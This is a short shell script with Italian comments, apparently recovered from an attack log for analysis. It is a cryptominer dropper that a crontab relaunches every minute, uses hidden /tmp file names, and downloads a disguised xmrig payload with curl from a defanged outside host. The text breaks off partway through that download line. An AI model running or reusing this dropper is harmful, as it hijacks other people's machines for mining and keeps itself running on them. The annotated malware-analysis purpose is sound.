#!/bin/sh
# Script di avvio scritto sul bersaglio via base64. Riformattato e commentato.
# <SENSOR> = identificativo derivato dall'IP del bersaglio (oscurato). TRONCATO dal log. NON ESEGUIRE.
B=/tmp/xmrig_pg<SENSOR>      # binario del miner
C=/tmp/.xc_pg<SENSOR>        # nome nascosto (dal prefisso "c": probabile config, non confermato)
O=/tmp/.xo_pg<SENSOR>        # nome nascosto (dal prefisso "o": probabile output, non confermato)

# se il miner e' gia' attivo non fa nulla: il crontab lo richiama ogni minuto
[ -x $B ] && pgrep -f "$B" >/dev/null 2>&1 && exit 0

# scarica il file mascherato; segue un'alternativa dopo || non recuperata
( curl -fsSL -m 120 hxxp://k.vietnam852[.]com:88/look/xmrig.x -o $B.x 2>/dev/null || curl -fsS
# ... [troncato]
